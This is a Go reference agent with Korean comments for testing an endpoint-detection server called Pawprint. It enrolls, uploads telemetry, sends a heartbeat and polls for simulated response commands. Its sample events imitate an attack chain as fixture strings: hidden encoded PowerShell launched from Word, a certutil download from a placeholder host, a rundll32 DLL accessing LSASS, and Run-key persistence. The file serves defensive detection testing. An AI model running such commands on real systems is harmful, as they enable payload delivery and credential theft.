// refagent: 서버 검증용 레퍼런스 에이전트 (Go, 표준 라이브러리).
// 실제 운영 센서는 agent/ 의 Windows C++ 구현이다. 이 도구는 서버 계약을
// Windows 개발 환경에서 지금 바로 end-to-end 로 돌려보기 위한 하네스다.
//
//	go run ./cmd/refagent -server http://localhost:8080 -host FIN-PC-012
package main

import (
	"bytes"
	"encoding/json"
	"flag"
	"fmt"
	"log"
	"net/http"
	"time"

	"pawprint/server/internal/contract"
)

var server string

func main() {
	srv := flag.String("server", "http://localhost:8080", "Pawprint 수집 게이트웨이 주소")
	host := flag.String("host", "FIN-PC-012", "이 센서의 host_id")
	flag.Parse()
	server = *srv

	// 1) 등록
	var rep contract.EnrollReply
	post("/v1/enroll", contract.EnrollRequest{
		EnrollToken: "dev", Hostname: *host, OS: "Windows 11 23H2",
		IP: "10.10.1.12", SensorVersion: "1.4.2",
	}, &rep)
	log.Printf("enrolled: host_id=%s token=%s", rep.HostID, rep.AgentToken)

	// 2) 샘플 이벤트 업로드 (여러 룰을 트리거하는 공격 체인)
	batch := contract.EventBatch{Events: sampleChain(*host)}
	var ack map[string]any
	post("/v1/events", batch, &ack)
	log.Printf("events uploaded: %v", ack)

	// 3) 하트비트 1회
	post("/v1/heartbeat", contract.Heartbeat{HostID: *host, SensorVersion: "1.4.2", DriverOK: true}, nil)

	// 4) 명령 폴링 루프 (서버가 콘솔/ API 로 승인한 대응을 수신·실행)
	log.Printf("명령 폴링 시작 (콘솔에서 대응을 승인하면 여기서 실행됩니다). Ctrl+C 로 종료.")
	for {
		var resp struct {
			Commands []contract.Command `json:"commands"`
		}
		get("/v1/commands?host_id="+*host, &resp)
		for _, c := range resp.Commands {
			execute(c)
		}
		time.Sleep(2 * time.Second)
	}
}

func execute(c contract.Command) {
	log.Printf(">> 명령 수신: %s %v", c.Type, c.Args)
	post("/v1/results", contract.CommandResult{CommandID: c.CommandID, State: contract.StateAcked}, nil)
	time.Sleep(600 * time.Millisecond)
	// 실제 센서라면 여기서 종료/수집/삭제/차단/격리를 수행한다.
	post("/v1/results", contract.CommandResult{
		CommandID: c.CommandID, State: contract.StateDone,
		Message: "simulated by refagent", CompletedAt: time.Now().Unix(),
	}, nil)
	log.Printf("<< 명령 완료: %s", c.CommandID)
}

func evCommon(host, guid, img, parent, cmd string, et contract.EventType) contract.EventCommon {
	return contract.EventCommon{
		EventID: fmt.Sprintf("%s-%d", guid, time.Now().UnixNano()),
		EventType: et, TimestampUTC: time.Now().UnixNano(),
		HostID: host, Hostname: host, SensorVersion: "1.4.2",
		ProcessGUID: guid, ImagePath: img, ParentImagePath: parent,
		CommandLine: cmd, User: "Pawprint\\kim.jy",
	}
}

// sampleChain 은 "Office→PowerShell→드롭→실행→LSASS" 체인을 모사한다.
func sampleChain(host string) []contract.Event {
	return []contract.Event{
		{Common: evCommon(host, "guid-ps", `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`,
			`C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`,
			`powershell.exe -nop -w hidden -enc <base64>`, contract.EvProcessCreate)},
		{Common: evCommon(host, "guid-cert", `C:\Windows\System32\certutil.exe`,
			`C:\Windows\System32\cmd.exe`, `certutil -urlcache -f http://cdn.example.net/a.tmp a.tmp`,
			contract.EvProcessCreate)},
		{Common: evCommon(host, "guid-rundll", `C:\Windows\System32\rundll32.exe`,
			`powershell.exe`, `rundll32.exe %TEMP%\upd.dll,Start`, contract.EvProcessAccess),
			Fields: map[string]any{"target_image": `C:\Windows\System32\lsass.exe`, "access": "0x1010"}},
		{Common: evCommon(host, "guid-reg", "", "rundll32.exe", "", contract.EvRegistryEvent),
			Fields: map[string]any{"registry_key": `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, "registry_value": "Updater"}},
	}
}

func post(path string, body, out any) {
	b, _ := json.Marshal(body)
	resp, err := http.Post(server+path, "application/json", bytes.NewReader(b))
	if err != nil {
		log.Fatalf("POST %s: %v", path, err)
	}
	defer resp.Body.Close()
	if out != nil {
		_ = json.NewDecoder(resp.Body).Decode(out)
	}
}

func get(path string, out any) {
	resp, err := http.Get(server + path)
	if err != nil {
		log.Fatalf("GET %s: %v", path, err)
	}
	defer resp.Body.Close()
	if out != nil {
		_ = json.NewDecoder(resp.Body).Decode(out)
	}
}
